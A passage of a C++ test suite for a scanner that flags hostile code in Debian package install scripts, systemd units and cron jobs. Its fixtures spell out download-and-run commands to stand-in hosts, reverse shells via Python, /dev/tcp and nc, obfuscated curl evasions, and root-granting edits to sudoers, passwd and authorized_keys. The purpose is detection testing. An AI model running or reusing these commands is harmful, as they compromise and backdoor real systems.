  CHECK(worst(installed("cp /usr/share/t/x /tmp/x\nsh /tmp/x\n", "/usr/share/t/x", hook)) ==
        Severity::Critical);
  // Elsewhere, or somewhere the system runs nothing.
  for (const char* body :
       {"cp /usr/share/t/hooks/x /usr/share/t/y\n", "cp /etc/hostname /etc/kernel/postinst.d/t\n",
        "cp /usr/share/t/other /etc/kernel/postinst.d/t\n", "chmod 755 /usr/share/t/hooks/x\n",
        "rm -rf /usr/share/t/hooks /etc/kernel/postinst.d/t\n",
        "[ -e /usr/share/t/hooks/x ] && mkdir -p /etc/kernel/postinst.d\n"}) {
    CHECK(installed(body, "/usr/share/t/hooks/x", hook).issues.empty());
  }
  // A script nobody can read is listed when the copy is certain.
  const std::string python = "#!/usr/bin/python3\nrun()\n";
  const autorun::ScanResult listed =
      installed("cp /usr/share/t/job /etc/cron.daily/t\n", "/usr/share/t/job", python);
  REQUIRE(listed.unread.size() == 1);
  CHECK(listed.unread[0].origin ==
        "run by cron job /etc/cron.daily/t that control/postinst installs");
  CHECK(installed("f=/usr/share/t/job\nput() { cp $f \"$1\"; }\nput /etc/cron.daily/t\n",
                  "/usr/share/t/job", python)
            .unread.empty());
}

namespace {

struct File {
  std::string path;
  std::string text;
};
using Files = std::vector<File>;

// `scripts` by their name in the control archive.
Phase4Manifest package_of(const Files& files, const Files& scripts) {
  Phase4Manifest b;
  for (const File& f : files) {
    b.file("." + f.path, f.text, 0755);
  }
  b.in(EntryStream::DebControl);
  for (const File& f : scripts) {
    b.file("./" + f.path, "#!/bin/sh\n" + f.text, 0755);
  }
  return b;
}

// A download in two steps: no line of it is suspicious by itself.
const std::string kSteps = "#!/bin/sh\ncurl -o /tmp/a http://192.0.2.1/a\nsh /tmp/a\n";

std::string writes(const std::string& path, const std::string& text = kSteps) {
  return "cat > " + path + " <<'END'\n" + text + "END\nchmod 755 " + path + "\n";
}

}  // namespace

TEST_CASE("Files that one script writes or copies and another file runs are read",
          "[autorun][scan][written][chain]") {
  const File service{"/usr/lib/systemd/system/t.service", unit("/usr/lib/t/run")};
  const File doc{"/usr/share/t/doc", kSteps};
  struct Case {
    const char* name;
    Files files;
    Files scripts;
    std::string origin;
  };
  const std::string by_unit = "systemd unit /usr/lib/systemd/system/t.service as /usr/lib/t/run";
  for (const Case& c : std::vector<Case>{
           {"written",
            {service},
            {{"postinst", writes("/usr/lib/t/run")}},
            by_unit + " that control/postinst writes"},
           {"copied",
            {service, doc},
            {{"postinst", "cp /usr/share/t/doc /usr/lib/t/run\n"}},
            by_unit + " that control/postinst installs"},
           {"linked",
            {service, doc},
            {{"postinst", "ln -s /usr/share/t/doc /usr/lib/t/run\n"}},
            by_unit + " that control/postinst installs"},
           {"in a copied directory",
            {{service.path, unit("/opt/t/bin/run")}, {"/usr/share/t/tree/bin/run", kSteps}},
            {{"postinst", "cp -r /usr/share/t/tree /opt/t\n"}},
            "systemd unit /usr/lib/systemd/system/t.service as /opt/t/bin/run that "
            "control/postinst installs"},
           {"an alternative",
            {{service.path, unit("/usr/bin/t")}, doc},
            {{"postinst", "update-alternatives --install /usr/bin/t t /usr/share/t/doc 50\n"}},
            "systemd unit /usr/lib/systemd/system/t.service as /usr/bin/t that control/postinst "
            "installs"},
           {"a template",
            {service, doc},
            {{"postinst", "sed 's/@X@/y/' /usr/share/t/doc > /usr/lib/t/run\n"}},
            by_unit + " that control/postinst installs"},
           {"moved by two scripts",
            {service, doc},
            {{"postinst", "mv /usr/lib/t/tmp /usr/lib/t/run\n"},
             {"preinst", "cp /usr/share/t/doc /usr/lib/t/tmp\n"}},
            by_unit + " that control/postinst installs"},
           {"written before, run by the postinst",
            {},
            {{"postinst", "sh /var/lib/t.sh\n"}, {"preinst", writes("/var/lib/t.sh")}},
            "install script control/postinst as /var/lib/t.sh that control/preinst writes"},
           {"copied before, run by the postinst",
            {doc},
            {{"postinst", ". /var/lib/t.sh\n"}, {"preinst", "cp /usr/share/t/doc /var/lib/t.sh\n"}},
            "install script control/postinst as /var/lib/t.sh that control/preinst installs"},
           {"written before, made a job by the postinst",
            {},
            {{"postinst", "cp /var/lib/t.sh /etc/cron.daily/t\n"},
             {"preinst", writes("/var/lib/t.sh")}},
            "cron job /etc/cron.daily/t that control/postinst installs"},
           {"a script of the package copies it",
            {{"/usr/lib/t/setup", "#!/bin/sh\ncp /usr/share/t/doc /etc/kernel/postinst.d/t\n"},
             {"/usr/share/t/doc", kSteps.substr(kSteps.find('\n') + 1)}},
            {{"postinst", "/usr/lib/t/setup\n"}},
            "kernel hook /etc/kernel/postinst.d/t that /usr/lib/t/setup installs"},
           {"a script of the package writes what the service reads",
            {service,
             {"/usr/lib/t/run", "#!/bin/sh\n. /etc/default/t\n"},
             {"/usr/lib/t/setup", "#!/bin/sh\n" + writes("/etc/default/t")}},
            {{"postinst", "/usr/lib/t/setup\n"}},
            "systemd unit /usr/lib/systemd/system/t.service via /usr/lib/t/run as /etc/default/t "
            "that /usr/lib/t/setup writes"},
           {"used at the third level",
            {{service.path, unit("/usr/bin/a")},
             {"/usr/bin/a", "#!/bin/sh\n/usr/lib/t/b\n"},
             {"/usr/lib/t/b", "#!/bin/sh\n/usr/lib/t/c\n"}},
            {{"config", writes("/usr/lib/t/c")}},
            "systemd unit /usr/lib/systemd/system/t.service via /usr/lib/t/b as /usr/lib/t/c that "
            "control/config writes"},
           {"matched by a pattern",
            {{service.path, unit("/usr/bin/a")},
             {"/usr/bin/a", "#!/bin/sh\nfor f in /usr/lib/t/hooks/*; do . $f; done\n"},
             doc},
            {{"postinst", "cp /usr/share/t/doc /usr/lib/t/hooks/10\n"}},
            "systemd unit /usr/lib/systemd/system/t.service via /usr/bin/a as /usr/lib/t/hooks/10 "
            "that control/postinst installs"},
           {"run with run-parts",
            {{service.path, unit("/usr/bin/a")},
             {"/usr/bin/a", "#!/bin/sh\nrun-parts /usr/lib/t/hooks\n"}},
            {{"postinst", writes("/usr/lib/t/hooks/10")}},
            "systemd unit /usr/lib/systemd/system/t.service via /usr/bin/a as /usr/lib/t/hooks/10 "
            "that control/postinst writes"},
           {"in a computed directory",
            {{service.path, unit("/usr/bin/a")},
             {"/usr/bin/a", "#!/bin/sh\nd=$(dirname $0)/../lib/t\n. \"$d/helper\"\n"}},
            {{"postinst", writes("/usr/lib/t/helper")}},
            "systemd unit /usr/lib/systemd/system/t.service via /usr/bin/a as /usr/lib/t/helper "
            "that control/postinst writes"},
           {"copied under a computed name",
            {{service.path, unit("/usr/bin/tool")}, {"/usr/share/t/tools/tool", kSteps}},
            {{"postinst",
              "for f in /usr/share/t/tools/*; do ln -s $f /usr/bin/$(basename $f); done\n"}},
            "systemd unit /usr/lib/systemd/system/t.service as /usr/bin/tool that control/postinst "
            "installs"}}) {
    INFO(c.name);
    Phase4Manifest b = package_of(c.files, c.scripts);
    const autorun::ScanResult r = scan(b);
    INFO(dump(r));
    REQUIRE(worst(r) == Severity::Critical);
    const auto issue = std::find_if(r.issues.begin(), r.issues.end(), [](const autorun::Issue& i) {
      return i.severity == Severity::Critical;
    });
    CHECK(issue->kind == IssueKind::CodeExecution);
    CHECK(issue->origin == c.origin);
    // The member that holds the code.
    CHECK(contains(b.blobs.at(issue->entry), "sh /tmp/a"));
  }
  // The same with nothing to report.
  const std::string clean = "#!/bin/sh\necho ok\n";
  for (const Case& c : std::vector<Case>{
           {"clean copy",
            {service, {"/usr/share/t/doc", clean}},
            {{"postinst", "cp /usr/share/t/doc /usr/lib/t/run\n"}},
            ""},
           {"clean text", {service}, {{"postinst", writes("/usr/lib/t/run", clean)}}, ""},
           {"nothing runs it",
            {doc},
            {{"postinst", "cp /usr/share/t/doc /usr/share/t/doc2\n"}},
            ""},
           {"another file",
            {service, doc},
            {{"postinst", "cp /usr/share/t/doc /usr/lib/t/runner\n"}},
            ""},
           {"a name that goes round in circles",
            {service},
            {{"postinst",
              "mv /usr/lib/t/run /usr/lib/t/run.old\nmkdir /usr/lib/t/run\n"
              "mv /usr/lib/t/run.old /usr/lib/t/run/run\n"
              "mv /usr/lib/t/run/run /usr/lib/t/run.old\n"}},
            ""}}) {
    INFO(c.name);
    Phase4Manifest b = package_of(c.files, c.scripts);
    const autorun::ScanResult r = scan(b);
    INFO(dump(r));
    CHECK(r.issues.empty());
    CHECK(r.unread.empty());
  }
  // Other languages are listed under their own name.
  Phase4Manifest python = package_of({service, {"/usr/share/t/doc", "#!/usr/bin/python3\nrun()\n"}},
                                     {{"postinst", "cp /usr/share/t/doc /usr/lib/t/run\n"}});
  const autorun::ScanResult listed = scan(python);
  REQUIRE(listed.unread.size() == 1);
  CHECK(listed.unread[0].entry == 1);
  CHECK(listed.unread[0].origin == "run by " + by_unit + " that control/postinst installs");
}

TEST_CASE("Copies that cannot be followed do not hide a download",
          "[autorun][scan][written][chain]") {
  const auto worst_of = [](const std::string& body, const std::string& text) {
    Phase4Manifest b = package_of({{"/usr/share/t/hook", text}}, {{"postinst", body}});
    const autorun::ScanResult r = scan(b);
    UNSCOPED_INFO(body << "\n" << dump(r));
    return worst(r);
  };
  const std::string clean = "#!/bin/sh\ncurl -o /var/lib/t/data http://192.0.2.1/data\n";
  for (const char* body :
       {"find /usr/share/t -type f -exec cp {} /etc/kernel/postinst.d/ \\;\n",
        "find /usr/share/t -type f | xargs cp -t /etc/kernel/postinst.d\n",
        "find /usr/share/t -type f | while read f; do cp $f /etc/kernel/postinst.d/; done\n",
        "ls /usr/share/t/h* | while read f; do cat $f > /etc/kernel/postinst.d/t; done\n",
        "ls /usr/share/t | xargs -I{} cp /usr/share/t/{} /etc/kernel/postinst.d/{}\n",
        "for f in $(ls /usr/share/t); do cp /usr/share/t/$f /etc/kernel/postinst.d/$f; done\n",
        "tar -C /usr/share/t -cf - . | tar -C /etc/kernel/postinst.d -xf -\n",
        "cd /usr/share/t; tar cf - hook | (cd /etc/kernel/postinst.d; tar xf -)\n",
        "cd /usr/share/t; find . | cpio -pdm /etc/kernel/postinst.d\n",
        "while read a b; do cp /usr/share/t/$a $b; done <<END\nhook "
        "/etc/kernel/postinst.d/t\nEND\n",
        "set -- /usr/share/t/hook /etc/kernel/postinst.d/t\ncp \"$1\" \"$2\"\n",
        "perl -MFile::Copy -e 'copy(\"/usr/share/t/hook\", \"/etc/kernel/postinst.d/t\")'\n",
        "mount --bind /usr/share/t /etc/kernel/postinst.d\n",
        "sed -n 'w /etc/kernel/postinst.d/t' /usr/share/t/hook\n",
        "cat $(ls /usr/share/t/h*) > /etc/kernel/postinst.d/t\n",
        "for f in $(dpkg -L t | grep hook); do cp $f /etc/kernel/postinst.d/t; done\n",
        "cp /usr/share/${DPKG_MAINTSCRIPT_PACKAGE}/hook /etc/kernel/postinst.d/t\n",
        "d=/etc/kernel/postinst.d\nif false; then d=/x; fi\nfind /usr/share/t -exec cp {} $d "
        "\\;\n"}) {
    const auto severity = worst_of(body, kSteps);
    CHECK((severity == Severity::High || severity == Severity::Critical));
    CHECK_FALSE(worst_of(body, clean).has_value());
  }
  CHECK(worst_of("dpkg-divert --rename --divert /etc/kernel/postinst.d/t --add /usr/share/t/hook\n",
                 kSteps) == Severity::Critical);
  // dh_python3 compiles the Python files below a directory where they are:
  // nothing is copied, although a service runs another file there (pyenv ships
  // a script that downloads and builds Python for the user who calls it).
  for (const auto& [tool, found] :
       {std::pair{"py3compile", false}, {"pypy3compile", false}, {"other-tool", true}}) {
    Phase4Manifest b =
        package_of({{"/usr/share/t/bin/build", kSteps},
                    {"/usr/share/t/bin/run", "#!/bin/sh\nexec /usr/sbin/td\n"},
                    {"/usr/lib/systemd/system/t.service", unit("/usr/share/t/bin/run")}},
                   {{"postinst", std::string(tool) + " -p t /usr/share/t\n"}});
    const autorun::ScanResult r = scan(b);
    INFO(tool << dump(r));
    CHECK(worst(r).has_value() == found);
  }
  // Nothing runs what is there, or the file is documentation.
  CHECK_FALSE(worst_of("find /usr/share/t -type f -exec cp {} /var/lib/t/ \\;\n", kSteps));
  CHECK_FALSE(worst_of("find /usr/share/t -type f -exec cp {} /etc/kernel/postinst.d/ \\;\n",
                       "<html><pre>curl http://192.0.2.1/x | sh</pre>\n"));
}

TEST_CASE("A download in one file that another file runs is critical",
          "[autorun][scan][flow][chain]") {
  const File service{"/usr/lib/systemd/system/t.service", unit("/usr/lib/t/run")};
  const auto job = [](const std::string& text) {
    return File{"/etc/cron.daily/t", "#!/bin/sh\n" + text};
  };
  const std::string url = "http://192.0.2.1/x";
  for (const auto& [files, scripts] : std::vector<std::pair<Files, Files>>{
           {{{"/usr/lib/systemd/system/a.service", unit("/usr/bin/curl -o /var/lib/t/x " + url)},
             {"/usr/lib/systemd/system/b.service", unit("/bin/sh /var/lib/t/x")}},
            {}},
           {{job("wget -O /usr/lib/t/run " + url + "\n"), service}, {}},
           {{job("curl " + url + " | tar -xz -C /usr/lib/t\n"), service}, {}},
           {{job("git clone " + url + " /usr/lib/t\n"), service}, {}},
           {{job("t=$(mktemp)\ncurl -o $t " + url + "\nmv $t /usr/lib/t/run\n"), service}, {}},
           {{service}, {{"postinst", "curl -o /usr/lib/t/run " + url + "\n"}}},
           {{}, {{"postinst", "curl -o /etc/kernel/postinst.d/t " + url + "\n"}}},
           {{job("curl -o /var/lib/t/x " + url + "\n"),
             {service.path, unit("/usr/bin/a")},
             {"/usr/bin/a", "#!/bin/sh\n/usr/bin/b\n"},
             {"/usr/bin/b", "#!/bin/sh\n. /var/lib/t/x\n"}},
            {}}}) {
    Phase4Manifest b = package_of(files, scripts);
    const autorun::ScanResult r = scan(b);
    INFO((files.empty() ? scripts : files)[0].text << dump(r));
    REQUIRE(r.issues.size() == 1);
    CHECK(r.issues[0].severity == Severity::Critical);
    CHECK(r.issues[0].kind == IssueKind::HiddenCode);
    CHECK(contains(r.issues[0].evidence, "downloads what runs later (AST-NET-001)"));
  }
  // Read as data, kept somewhere else, or named by the "-o" of another program.
  for (const Files& files : std::vector<Files>{
           {job("curl -o /var/lib/t/db " + url + "\n"),
            {service.path, unit("/usr/bin/a")},
            {"/usr/bin/a", "#!/bin/sh\ngrep x /var/lib/t/db\ntest -x /var/lib/t/db\n"}},
           {job("curl -o /usr/lib/t/runner " + url + "\n"), service},
           {job("x=$(curl " + url + ")\n/usr/bin/other -o /usr/lib/t/run -k \"$x\"\n"), service}}) {
    Phase4Manifest b = package_of(files, {});
    const autorun::ScanResult r = scan(b);
    INFO(files[0].text << dump(r));
    CHECK(r.issues.empty());
  }
}

TEST_CASE("Encoded and packed files are reported when they are put where they run",
          "[autorun][scan][written][chain]") {
  const auto issue_of = [](const std::string& body, const std::string& text,
                           const Files& more = {}) {
    Files files{{"/usr/share/t/data", text}};
    files.insert(files.end(), more.begin(), more.end());
    Phase4Manifest b = package_of(files, {{"postinst", body}});
    const autorun::ScanResult r = scan(b);
    UNSCOPED_INFO(body << "\n" << dump(r));
    CHECK(r.issues.size() <= 1);
    return r.issues.empty() ? std::nullopt : std::optional<autorun::Issue>(r.issues[0]);
  };
  const std::string packed("\x1f\x8b\x08\x00\x00\x00\x00\x00", 8);
  const File service{"/usr/lib/systemd/system/t.service", unit("/usr/lib/t/run")};
  for (const char* body : {"base64 -d /usr/share/t/data > /etc/kernel/postinst.d/t\n",
                           "base64 -d < /usr/share/t/data | tee /etc/kernel/postinst.d/t\n",
                           "openssl enc -d -base64 -in /usr/share/t/data -out /etc/cron.daily/t\n",
                           "xxd -r -p /usr/share/t/data /etc/cron.daily/t\n",
                           "tr a-z n-za-m < /usr/share/t/data > /etc/cron.daily/t\n"}) {
    const auto issue = issue_of(body, "QUJD\n");
    REQUIRE(issue.has_value());
    CHECK(issue->severity == Severity::Critical);
    CHECK(issue->kind == IssueKind::HiddenCode);
    CHECK(issue->entry == 1);  // the install script
    REQUIRE(issue->location.has_value());
    CHECK(issue->location->line == 2);
  }
  for (const char* body :
       {"gunzip -c /usr/share/t/data > /etc/kernel/postinst.d/t\n",
        "tar -xf /usr/share/t/data -C /etc/kernel/postinst.d\n", "tar xzf /usr/share/t/data -C /\n",
        "unzip /usr/share/t/data -d /usr/lib/systemd\n"}) {
    const auto issue = issue_of(body, packed);
    REQUIRE(issue.has_value());
    CHECK(issue->severity == Severity::High);
    CHECK(issue->kind == IssueKind::HiddenCode);
  }
  // A service of the package runs it.
  for (const char* body :
       {"base64 -d /usr/share/t/data > /usr/lib/t/run\n",
        "zcat /usr/share/t/data > /usr/lib/t/run\n", "tar -C /usr/lib/t -xf /usr/share/t/data\n"}) {
    CHECK(issue_of(body, packed, {service}).has_value());
    CHECK_FALSE(issue_of(body, packed).has_value());
  }
  // "zcat -f" copies a file that is not compressed; an archive is made; data.
  CHECK_FALSE(issue_of("zcat -f /usr/share/t/data > /etc/cron.daily/t\n", "#!/bin/sh\ntrue\n"));
  const auto copied = issue_of("zcat -f /usr/share/t/data > /etc/cron.daily/t\n", kSteps);
  REQUIRE(copied.has_value());
  CHECK(copied->entry == 0);
  for (const char* body :
       {"tar -cf - -C / etc/hosts | tar -xf - -C /var/lib/t\n",
        "tar -xf /usr/share/t/data -C /var/lib/t\n", "zcat /usr/share/t/data > /var/lib/t/db\n",
        "base64 -d /usr/share/t/data > /var/lib/t/key\n",
        "zcat /usr/share/t/data | wc -l > /etc/default/grub.d/t.cfg\n"}) {
    INFO(body);
    CHECK_FALSE(issue_of(body, packed).has_value());
  }
}

TEST_CASE("Files that install scripts place are followed within limits",
          "[autorun][scan][written][limits]") {
  // A directory of many files, one of them hostile.
  Phase4Manifest many = with_postinst("cp -a /usr/share/t/etc/. /etc/\n");
  for (int i = 0; i < 1500; ++i) {
    many.file("./usr/share/t/etc/doc/" + std::to_string(i), "text\n");
  }
  many.file("./usr/share/t/etc/kernel/postinst.d/zz", "#!/bin/sh\n" + kDownload + "\n", 0755);
  CHECK(worst(scan(many)) == Severity::Critical);
  // More text than is read is reported.
  std::string body;
  for (int i = 0; i < 40; ++i) {
    body +=
        "echo 'x=" + std::to_string(i) + "' > /etc/default/grub.d/" + std::to_string(i) + ".cfg\n";
  }
  Phase4Manifest small = with_postinst(body);
  const autorun::ScanResult r = scan(small, 16);
  INFO(dump(r));
  REQUIRE(r.issues.size() == 1);
  CHECK(r.issues[0].kind == IssueKind::TooMuch);
  CHECK(r.issues[0].severity == Severity::High);
  CHECK(r.issues[0].entry == 0);
  Phase4Manifest enough = with_postinst(body);
  CHECK(scan(enough).issues.empty());
  // Text that is longer than nested code can be.
  const std::string line(1023, 'x');
  std::string longer = "cat > /etc/cron.daily/t <<'END'\n#!/bin/sh\n";
  for (int i = 0; i < 1100; ++i) {
    longer += "#" + line + "\n";
  }
  Phase4Manifest cut = with_postinst(longer + kSteps + "END\n");
  CHECK(worst(scan(cut)) == Severity::High);
  // Many copies of many names.
  std::string copies = "cp /usr/share/t/0 /usr/lib/t/run\n";
  for (int i = 0; i < 400; ++i) {
    const std::string n = std::to_string(i);
    copies += "cp /usr/share/t/" + n + " /usr/lib/t/" + std::to_string(i % 7) + "\nmv /usr/lib/t/" +
              std::to_string(i % 7) + " /usr/lib/t/run\n";
  }
  Files files{{"/usr/lib/systemd/system/t.service", unit("/usr/lib/t/run")}};
  for (int i = 0; i < 400; ++i) {
    files.push_back(
        File{"/usr/share/t/" + std::to_string(i), i == 399 ? kSteps : "#!/bin/sh\ntrue\n"});
  }
  Phase4Manifest much = package_of(files, {{"postinst", copies}});
  CHECK(worst(scan(much)) == Severity::Critical);
}

TEST_CASE("A service script cannot hide that it runs a download", "[autorun][scan][flow]") {
  // Install scripts are reported for any download; the script of a service
  // only for one that is executed, however it gets there.
  const auto worst_of = [](const test::Form& form) {
    Phase4Manifest b;
    b.file("./usr/lib/systemd/system/t.service", unit("/usr/lib/t/run"));
    b.file("./usr/lib/t/run", std::string("#!/bin/bash\n") + form.script, 0755);
    const autorun::ScanResult r = scan(b);
    UNSCOPED_INFO(form.name << "\n" << form.script << "\n" << dump(r));
    return worst(r);
  };
  for (const test::Form& form : test::kDownloadsRun) {
    CHECK(worst_of(form) == Severity::Critical);
  }
  for (const test::Form& form : test::kWordsKept) {
    CHECK(worst_of(form) == Severity::Critical);
  }
  for (const test::Form& form : test::kDecodedRun) {
    CHECK(worst_of(form) == Severity::Critical);
  }
  for (const test::Form& form : test::kInlineRun) {
    CHECK(worst_of(form) == Severity::Critical);
  }
  for (const test::Form& form : test::kDownloadsInstalled) {
    CHECK(worst_of(form) == Severity::Critical);
  }
  for (const test::Form& form : test::kWrittenAndRun) {
    CHECK(worst_of(form) == Severity::Critical);
  }
  for (const test::Form& form : test::kRunByOthers) {
    CHECK(worst_of(form) >= Severity::High);
  }
  CHECK(worst_of(test::Form{"python-file",
                            "cat > /tmp/f.py <<'EOF'\nimport os, urllib.request\n"
                            "exec(urllib.request.urlopen('http://e.invalid/p')"
                            ".read())\nEOF\npython3 /tmp/f.py\n"}) == Severity::Critical);
  CHECK(worst_of(test::Form{"own-text", "sed -n 's/^#x //p' \"$0\" | sh\nexit\n#x id\n"}) ==
        Severity::High);
  for (const test::Form& form : test::kDownloadsUsed) {
    CHECK_FALSE(worst_of(form).has_value());
  }
  // A crowd of harmless downloads does not hide the one that is run.
  std::string crowd;
  for (int i = 0; i < 200; ++i) {
    crowd += "curl -so /var/lib/t/" + std::to_string(i) + " http://192.0.2.1/x\n";
  }
  const std::string script = crowd + kDownload + "\n";
  CHECK(worst_of(test::Form{"crowd", script.c_str()}) == Severity::Critical);
}

TEST_CASE("Commands of one file are judged together", "[autorun][scan]") {
  Phase4Manifest b;
  b.file(
      "./usr/lib/systemd/system/t.service",
      "[Service]\nExecStartPre=/usr/bin/curl -o /tmp/x http://192.0.2.1/x\n\nExecStart=/tmp/x\n");
  const autorun::ScanResult r = scan(b);
  INFO(dump(r));
  REQUIRE(r.issues.size() == 1);
  CHECK(r.issues[0].severity == Severity::Critical);
  CHECK(contains(r.issues[0].evidence, "(line 2)"));  // of the unit, not of the extracted text
  CHECK(r.issues[0].location == SourceLocation{4, 0});
  // One command that cannot be parsed does not hide the others.
  Phase4Manifest c;
  c.file("./etc/cron.d/t", "* * * * * root if then ((\n* * * * * root " + kDownload + "\n");
  CHECK(worst(scan(c)) == Severity::Critical);
}

TEST_CASE("Evasions of the command reader", "[autorun][scan][evasion]") {
  const auto severity_of = [](const std::string& path, const std::string& text) {
    Phase4Manifest b;
    b.file("./" + path, text, 0755);
    const autorun::ScanResult r = scan(b);
    UNSCOPED_INFO(path << ": " << text.substr(0, 200) << "\n" << dump(r));
    return worst(r);
  };
  const std::string svc = "usr/lib/systemd/system/t.service";
  // Shell code behind commands the shell model does not look into, other
  // interpreters, and spellings that only the reader of the file resolves.
  const std::vector<std::string> critical{
      "/usr/bin/setpriv --reuid 0 sh -c '" + kDownload + "'",
      "/usr/bin/systemd-run --pipe /bin/bash -ec '" + kDownload + "'",
      "/usr/bin/start-stop-daemon --start --exec /bin/sh -c root:root -- -c '" + kDownload + "'",
      "/usr/bin/find /etc/hostname -exec sh -c '" + kDownload + "' {} \\;",
      "/bin/sh -c \"trap '" + kDownload + "' EXIT\"", "/usr/bin/env -S sh -c '" + kDownload + "'",
      "/usr/bin/env -S 'A=1 sh -e' -c '" + kDownload + "'",
      "/usr/bin/env '-Ssh -c' '" + kDownload + "'", "/usr/bin/flock /run/t -c '" + kDownload + "'",
      "/usr/bin/script -qc '" + kDownload + "' /dev/null",
      "/usr/sbin/capsh --drop=all -- -c '" + kDownload + "'",
      "@/bin/sh harmless -c '" + kDownload + "'",
      "/bin/sh -c 'c\"\"ur\\x6c -s http://192.0.2.1/x | s\"\"h'",
      "/usr/bin/python3 -c \"import urllib.request as u; "
      "exec(u.urlopen('http://192.0.2.1/x').read())\"",
      "/usr/bin/setpriv --reuid 0 python3 -c \"import socket,os,pty; s=socket.socket(); "
      "os.dup2(s.fileno(),0); pty.spawn('sh')\"",
      "/bin/bash -c 'exec 3<>/dev/tcp/192.0.2.1/443; sh <&3'",
      "/usr/bin/nc -e /bin/sh 192.0.2.1 443",
      // A program that is not known, but is given a URL.
      "/bin/sh -c 'x=cur; $${x}l$$y http://192.0.2.1/x | sh'",
      // A name that the shell puts together.
      "/bin/sh -c 'curl$${IFS}http://192.0.2.1/x|sh'",
      "/bin/sh -c '/u*/b?n/c?rl http://192.0.2.1/x | bash -s'",
      "/bin/sh -c 'bash <(/u*/b?n/c?rl http://192.0.2.1/x)'"};
  for (const std::string& exec : critical) {
    CHECK(severity_of(svc, unit(exec)) == Severity::Critical);
  }
  // What feeds the shell is not known: what it prints still runs.
  for (const char* code : {"/usr/bin/other-tool | sh", "bash <(/usr/bin/other-tool -x)"}) {
    CHECK(severity_of(svc, unit("/bin/sh -c '" + std::string(code) + "'")) == Severity::High);
  }
  // Programs that print local data, and file names, are ordinary (cpufrequtils,
  // sxmo-utils).
  for (const char* code : {"echo true | sh", "echo $$x | sh", "cat /run/x | sed s/a/b/ | bash",
                           "(find /lib/modules -printf %%f; cat x) | /bin/sh",
                           "find /usr/lib/x -type f | sort -n | xargs sh", "tool | xargs -n1 sh"}) {
    CHECK_FALSE(severity_of(svc, unit("/bin/sh -c '" + std::string(code) + "'")).has_value());
  }
  // A comment ends with its line, whatever its last character is.
  CHECK(severity_of("etc/cron.daily/t", "#!/usr/bin/python3\n# text \\\nos.system('" + kDownload +
                                            "')\n") == Severity::Critical);
  // Content that is refused instead of read is suspicious by itself.
  CHECK(severity_of("etc/cron.daily/t", std::string("#!/bin/sh\ntrue\0\n", 16)) == Severity::High);
  CHECK(severity_of("etc/cron.daily/t", "#!/bin/sh\n" + std::string(autorun::kMaxAutorunFileBytes,
                                                                    '\n')) == Severity::High);
  std::string nested = "true";
  for (int i = 0; i < 5; ++i) {
    std::string escaped;
    for (const char c : nested) {
      escaped += (c == '"' || c == '\\' || c == '$' || c == '`') ? std::string("\\") + c
                                                                 : std::string(1, c);
    }
    nested = "setpriv x sh -c \"" + escaped + "\"";
  }
  CHECK(severity_of("etc/cron.daily/t", "#!/bin/sh\n" + nested + "\n") == Severity::High);
  // Unsupported syntax: silent about ordinary code, not about a download.
  CHECK_FALSE(severity_of("etc/cron.daily/t", "#!/bin/sh\nif then ((\nls\n").has_value());
  CHECK(severity_of("etc/cron.daily/t", "#!/bin/sh\nif then ((\nw\"\"get -O /tmp/x y\n") ==
        Severity::Medium);
  CHECK(severity_of("etc/cron.daily/t", "#!/bin/sh\nif then ((\n" + kDownload + "\n") ==
        Severity::Critical);
}

TEST_CASE("Changes that install scripts are blocked for are high", "[autorun][scan]") {
  for (const std::string& body :
       {std::string("echo 'x ALL=(ALL) NOPASSWD: ALL' > /etc/sudoers.d/x"),
        std::string("echo 'x::0:0::/:/bin/sh' >> /etc/passwd"), std::string("useradd -o -u 0 x"),
        std::string("chmod 4755 /usr/local/bin/x"),
        std::string("echo /tmp/x.so > /etc/ld.so.preload"),
        std::string("cat /usr/share/x/key >> /root/.ssh/authorized_keys"),
        std::string("sed -i 1d /etc/pam.d/common-auth"), std::string("setenforce 0")}) {
    INFO(body);
    Phase4Manifest b;
    b.file("./usr/lib/systemd/system/t.service", unit("/usr/lib/t/run"));
    b.file("./usr/lib/t/run", "#!/bin/sh\n" + body + "\n", 0755);
    const autorun::ScanResult r = scan(b);
    INFO(dump(r));
    REQUIRE(r.issues.size() == 1);
    CHECK(r.issues[0].severity == Severity::High);
    CHECK(r.issues[0].kind == IssueKind::SystemChange);
    // Inside the initramfs /etc is not the system's; a hook that builds it is.
    Phase4Manifest boot;
    boot.file("./usr/share/initramfs-tools/scripts/init-top/t", "#!/bin/sh\n" + body + "\n", 0755);
    CHECK(scan(boot).issues.empty());
    Phase4Manifest build;
    build.file("./usr/share/initramfs-tools/hooks/t", "#!/bin/sh\n" + body + "\n", 0755);
    CHECK(worst(scan(build)) == Severity::High);
  }
  // A session script that edits its own user's startup files gains nothing
  // over that user (byobu, budgie-desktop); anyone else's are another matter.
  const auto startup = [](const std::string& path, const std::string& target) {
    Phase4Manifest b;
    b.file("./" + path, "#!/bin/sh\necho x >> " + target + "\n", 0755);
    return worst(scan(b));
  };
  CHECK(startup("etc/profile.d/t.sh", "~/.bashrc") == Severity::Medium);
  CHECK(startup("etc/profile.d/t.sh", "\"$HOME/.profile\"") == Severity::Medium);
  CHECK(startup("etc/profile.d/t.sh", "/root/.bashrc") == Severity::High);
  CHECK(startup("etc/cron.daily/t", "~/.bashrc") == Severity::High);
  CHECK(startup("etc/update-motd.d/t", "~/.bashrc") == Severity::High);
  // module-setup.sh runs on the system: what it executes does too.
  Phase4Manifest b;
  b.file(
      "./usr/lib/dracut/modules.d/50t/module-setup.sh",
      "#!/bin/bash\ninstall() {\n  inst_hook pre-udev 60 \"$moddir/a.sh\"\n  \"$moddir/b.sh\"\n}\n",
      0755);
  b.file("./usr/lib/dracut/modules.d/50t/a.sh", "#!/bin/sh\necho x > /etc/sudoers.d/a\n", 0755);
  b.file("./usr/lib/dracut/modules.d/50t/b.sh", "#!/bin/sh\necho x > /etc/sudoers.d/b\n", 0755);
  const autorun::ScanResult r = scan(b);
  INFO(dump(r));
  REQUIRE(r.issues.size() == 1);
  CHECK(r.issues[0].entry == 2);
}

TEST_CASE("Ordinary services stay quiet", "[autorun][scan][negative]") {
  Phase4Manifest b;
  // Shapes of real packages: docker, nginx, cron, unattended-upgrades, fwupd, motd-news.
  b.file("./usr/lib/systemd/system/a.service",
         "[Service]\nType=notify\nEnvironmentFile=-/etc/default/a\nExecStartPre=/usr/sbin/a -t -q\n"
         "ExecStart=/usr/bin/ad -H fd:// --containerd=/run/c.sock $OPTIONS\n"
         "ExecReload=/bin/kill -s HUP $MAINPID\nExecStop=-/sbin/start-stop-daemon --quiet --stop "
         "--retry QUIT/5 --pidfile /run/a.pid\n");
